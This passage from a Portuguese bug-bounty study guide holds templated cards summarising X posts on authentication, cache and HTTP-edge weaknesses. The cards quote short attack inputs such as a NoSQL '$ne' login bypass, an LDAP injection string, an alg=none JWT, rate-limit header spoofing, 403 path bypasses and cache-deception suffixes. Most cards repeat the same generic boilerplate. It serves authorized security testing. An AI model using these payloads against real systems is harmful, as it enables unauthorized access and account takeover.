**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@yogsec — 21/10/2026 — post](https://x.com/yogsec/status/2112934539916087405)

*Resumo fiel do post:* @yogsec: Bug Bounty Tip: CSRF via Token Signals. Look for state-changing requests (email change, password reset, role update) missing CSRF tokens or with predictable/static tokens. Test payload: remove the csrf_token param or swa…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 670. Rate Limit Bypass via Header Spoofing. Look for POST /login or POST /send-otp returning 429. Test by rotating 

**Categoria:** Autenticação e sessão

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@yogsec — 19/10/2026 — post](https://x.com/yogsec/status/2112292237254246878)

*Resumo fiel do post:* @yogsec: Bug Bounty Tip: Rate Limit Bypass via Header Spoofing. Look for POST /login or POST /send-otp returning 429. Test by rotating headers per request: X-Forwarded-For: 1.1.1.1, X-Real-IP, X-Originating-IP, X-Client-IP, CF-Co…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 672. NoSQL Injection via JSON Operator Injection. Look for POST /login with JSON or GET /api/users?role=admin. Test

**Categoria:** Autenticação e sessão

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@yogsec — 17/10/2026 — post](https://x.com/yogsec/status/2111298301941444943)

*Resumo fiel do post:* @yogsec: Bug Bounty Tip: NoSQL Injection via JSON Operator Injection. Look for POST /login with JSON or GET /api/users?role=admin. Test by injecting MongoDB operators: {"username":{"$ne":null},"password":{"$ne":null}} or ?role[$n…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 674. LDAP Injection via Payload Fuzzing. Look for login forms and search fields backed by LDAP (Active Directory, S

**Categoria:** Autenticação e sessão

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@yogsec — 24/10/2026 — post](https://x.com/yogsec/status/2113939513341091926)

*Resumo fiel do post:* @yogsec: Bug Bounty Tip: LDAP Injection via Payload Fuzzing. Look for login forms and search fields backed by LDAP (Active Directory, SSO). Test payload: *)(uid=*))(|(uid=*. If it bypasses auth or returns extra records, LDAP Inje…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 676. VIEH JWT Hunting Tips. Decode every JWT. Check: alg, kid, jku, x5u, exp, aud, iss. Most findings come from inc

**Categoria:** Autenticação e sessão

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@viehgroup — 03/07/2026 — post](https://x.com/viehgroup/status/2073020609454596398)

*Resumo fiel do post:* @viehgroup: VIEH JWT Hunting Tips. Decode every JWT. Check: alg, kid, jku, x5u, exp, aud, iss. Most findings come from incorrect validation, not from cracking JWTs. Understanding how the server verifies tokens is far more valuable t…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 677. Day 25/30 — JWT ATTACKS. Tools: jwt_tool, JSON Web Tokens Burp extension, hashcat mode 16500. Attacks to test:

**Categoria:** Autenticação e sessão

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@rootxvishal — 07/06/2026 — post](https://x.com/rootxvishal/status/2063527097415655493)

*Resumo fiel do post:* @rootxvishal: Day 25/30 — JWT ATTACKS. Tools: jwt_tool, JSON Web Tokens Burp extension, hashcat mode 16500. Attacks to test: 1. alg=none acceptance eyJhbGciOiJub25lIn0... 2. key confusion RS256->HS256.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 678. The difference between a 401 Unauthorized and a critical Account Takeover is often just a single unvalidated J

**Categoria:** Autenticação e sessão

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@Bug_Breakdown — 16/09/2026 — post](https://x.com/Bug_Breakdown/status/2100182499775463799)

*Resumo fiel do post:* @Bug_Breakdown: The difference between a 401 Unauthorized and a critical Account Takeover is often just a single unvalidated JWT header. Bug: JWT Signature Validation Bypasses. Developers treat JWTs like magic opaque tokens, but the ser…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 688. Always test password reset endpoints without providing tokens or by reusing old ones. You'

**Categoria:** Autenticação e sessão

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@spectat0rguy — 03/06/2025 — post](https://x.com/spectat0rguy/status/1929788520270287022)

*Resumo fiel do post:* @spectat0rguy: Bug Bounty Tip: Always test password reset endpoints without providing tokens or by reusing old ones. You'd be surprised how many apps forget to invalidate them.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 692. ATO via SSO: login SSO com e-mail X + registro local com o mesmo e-mail sem verificação pode colidir a conta

**Categoria:** Autenticação e sessão

**Princípio e por que importa.** Dois provedores de identidade no mesmo e-mail sem vínculo seguro colidem no user record. Distinta de OAuth account linking (Day 37 já usada): aqui o eixo é registro local pós-SSO sem verificação.

**Quando se aplica.** Apps com SSO + registro por e-mail.

**Como validar em alvo autorizado ou laboratório.** 1) SSO com e-mail que você controla. 2) Logout. 3) Registro local com o mesmo e-mail sem clicar no verify. 4) Veja se herda a sessão/dados. 5) Só e-mails seus.

**Exemplo hipotético.** Hipótese: o registro local entra na conta criada via Google sem provar a caixa de entrada.

**Evidência e critério de sucesso.** As duas sequências e o estado final.

**Armadilha e falso positivo.** Não teste com e-mail de terceiros.

**Fonte no X.** [@0xRAYAN7 — 12/01/2025 — post](https://x.com/0xRAYAN7/status/1878307812973162782)

*Resumo fiel do post:* @0xRAYAN7: ATO via SSO — o app auto-loga após registro sem validar e-mail? Há Google/Facebook? Faça SSO com um e-mail e registre conta nova com o mesmo e-mail.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

## HTTP, cache e borda

### 610. Test CORS configurations carefully. Don't stop when you see Access-Control-Allow-Origin: *. Ask: does the endp

**Categoria:** HTTP, cache e borda

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 03/09/2026 — post](https://x.com/NitinGavhane_/status/2095590832338604108)

*Resumo fiel do post:* @NitinGavhane_: Day 13/999 — Test CORS configurations carefully. Don't stop when you see Access-Control-Allow-Origin: *. Ask: does the endpoint return sensitive data? Are credentials allowed? Is the origin dynamically reflected? Are tru…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 617. Test HTTP Parameter Pollution (HPP).

**Categoria:** HTTP, cache e borda

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 16/09/2026 — post](https://x.com/NitinGavhane_/status/2100322176541040955)

*Resumo fiel do post:* @NitinGavhane_: Day 25/999 — Bug Bounty Tip  Test HTTP Parameter Pollution (HPP).  When the same parameter appears multiple times, different layers may interpret it differently.  Example:  "?role=user&role=admin"

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 634. Não fuze só valores — fuze a estrutura do request (JSON↔XML↔form, nested onde esperava escalar)

**Categoria:** HTTP, cache e borda

**Princípio e por que importa.** Parsers e AuthZ divergem por Content-Type e shape. O mesmo semantic payload em outro envelope contorna a checagem que só via o formato da UI. Distinta de mass assignment (624/635): aqui o eixo é o envelope/shape, não o campo extra role=admin.

**Quando se aplica.** APIs que aceitam mais de um Content-Type ou parsers permissivos.

**Como validar em alvo autorizado ou laboratório.** 1) Capture o request legítimo. 2) Reenvie como XML/form/multipart e com nested onde era escalar. 3) Compare AuthZ e validação. 4) Contas suas.

**Exemplo hipotético.** Hipótese: application/json rejeita role; form-urlencoded role=admin passa.

**Evidência e critério de sucesso.** Os dois Content-Types e a diferença de resposta.

**Armadilha e falso positivo.** Não force parsers até DoS. Um par de shapes basta.

**Fonte no X.** [@whotfbunny — 06/08/2026 — post](https://x.com/whotfbunny/status/2085411806844260513)

*Resumo fiel do post:* @whotfbunny: não fuze só parâmetros — fuze a estrutura. Poucos mutam o formato: JSON→XML, JSON→form-data, arrays/objetos aninhados onde se espera escalar, Content-Types diferentes.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 637. Cache deception método: ache EP sensível → confirme headers de cache (CF-Cache-Status/Age/X-Cache) → só então teste o sufixo estático

**Categoria:** HTTP, cache e borda

**Princípio e por que importa.** Deception só importa se a borda realmente cacheia. Headers de cache são o gate; o sufixo .css é o passo 2. Distinta de 662 (sufixo .css direto): aqui o leitor só tenta deception depois do oráculo de headers.

**Quando se aplica.** APIs autenticadas atrás de CDN.

**Como validar em alvo autorizado ou laboratório.** 1) GET autenticado no EP. 2) Leia headers de cache. 3) Se HIT/Age>0 ou policy cacheável, repita com /ep.css e releia deslogado. 4) PII redigida.

**Exemplo hipotético.** Hipótese: /api/me com CF-Cache-Status: HIT; /api/me.css deslogado devolve o mesmo JSON.

**Evidência e critério de sucesso.** Headers + corpo redigido nas duas condições.

**Armadilha e falso positivo.** Sem evidência de cache, .css sozinho é ruído.

**Fonte no X.** [@darkshadow2bd — 18/10/2025 — post](https://x.com/darkshadow2bd/status/1979432305119948957)

*Resumo fiel do post:* @darkshadow2bd: método fácil — (1) ache API sensível; (2) olhe Cache-Control, CF-Cache-Status, Via, X-Cache, ETag, Age; se cacheia, tente web cache deception.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 638. Cache deception mais simples: abra o perfil autenticado, copie a URL, abra em Incógnito — se o PII aparecer, a borda cacheou

**Categoria:** HTTP, cache e borda

**Princípio e por que importa.** Se a resposta autenticada foi cacheada na URL "limpa", o Incógnito a recebe sem cookie. Distinta de 197943/662 (método com headers/sufixo): aqui o teste é a URL tal como a UI a serve, sem sufixo — útil quando a própria path já é chave de cache errada.

**Quando se aplica.** Páginas de perfil/settings com URL estável.

**Como validar em alvo autorizado ou laboratório.** 1) Login, abra o perfil, refresh. 2) Copie a URL. 3) Incógnito sem cookie. 4) Se PII aparecer, relate. 5) Redija.

**Exemplo hipotético.** Hipótese: /account/profile em Incógnito mostra o e-mail da sessão anterior.

**Evidência e critério de sucesso.** Screenshot/HTML redigido das duas sessões.

**Armadilha e falso positivo.** Falsos positivos: página pública de perfil. Confirme que era dado autenticado.

**Fonte no X.** [@CyberMehul — 15/12/2024 — post](https://x.com/CyberMehul/status/1868357857592398126)

*Resumo fiel do post:* @CyberMehul: web cache deception simples — vá ao perfil, refresh, copie o link e abra em Incógnito.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 642. How to find detailed errors in APIs? 1. Send a string instead of a number (age=ddd) 2. Remove necessary params

**Categoria:** HTTP, cache e borda

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@InonShkedy — 13/07/2021 — post](https://x.com/InonShkedy/status/1414966799574126600)

*Resumo fiel do post:* @InonShkedy: -TIP 13/31- How to find detailed errors in APIs? 1. Send a string instead of a number (age=ddd) 2. Remove necessary params 3. Break JSON structure (remove '}') 4. Remove necessary headers/cookies

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 655. Symfony is vulnerable to web cache poisoning via the "X-Forwarded-Prefix" header. I've just added this header 

**Categoria:** HTTP, cache e borda

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@albinowax — 25/11/2021 — post](https://x.com/albinowax/status/1463887316011913221)

*Resumo fiel do post:* @albinowax: Symfony is vulnerable to web cache poisoning via the "X-Forwarded-Prefix" header. I've just added this header to Param Miner so it should get detected automatically. For more info on cache poisoning, check our WebSecAcad…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 656. Param Miner can now break through & poison aggressive caching configurations by placing a cache-buster in the 

**Categoria:** HTTP, cache e borda

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@albinowax — 29/04/2021 — post](https://x.com/albinowax/status/1387765556011483145)

*Resumo fiel do post:* @albinowax: Param Miner can now break through & poison aggressive caching configurations by placing a cache-buster in the path. Please note this technique upsets some servers. You can use Burp's shiny new Logger to check it's workin…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 662. Cache Deception via Static Extension Look for authenticated pages like GET /account/settings. Test by appendin

**Categoria:** HTTP, cache e borda

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@yogsec — 04/11/2026 — post](https://x.com/yogsec/status/2117999017389105267)

*Resumo fiel do post:* @yogsec: Bug Bounty Tip: Cache Deception via Static Extension Look for authenticated pages like GET /account/settings. Test by appending static extensions: /account/settings.css, /api/me.json, or /account/settings/logo.png. Then…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 665. CORS Misconfig via Origin Signals. Look for API endpoints returning Access-Control-Allow-Origin - check Access

**Categoria:** HTTP, cache e borda

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@yogsec — 21/10/2026 — post](https://x.com/yogsec/status/2112912171038286299)

*Resumo fiel do post:* @yogsec: Bug Bounty Tip: CORS Misconfig via Origin Signals. Look for API endpoints returning Access-Control-Allow-Origin - check Access-Control-Allow-Credentials: true and reflected origin values. Test payload: Origin: evil.com -…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 671. 403 Bypass via Path Fuzzing. Look for GET /admin returning 403. Test path variations: /admin/, /admin/., /admi

**Categoria:** HTTP, cache e borda

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@yogsec — 19/10/2026 — post](https://x.com/yogsec/status/2112219343992099310)

*Resumo fiel do post:* @yogsec: Bug Bounty Tip: 403 Bypass via Path Fuzzing. Look for GET /admin returning 403. Test path variations: /admin/, /admin/., /admin%2f, /admin%20, /admin..;/, /%2e/admin, /ADMIN, /admin?, /admin#, /./admin, and header tricks…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 673. HTTP Request Smuggling. Look for front-end/back-end setups (CDN, reverse proxy). Test payload: send conflictin

**Categoria:** HTTP, cache e borda

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

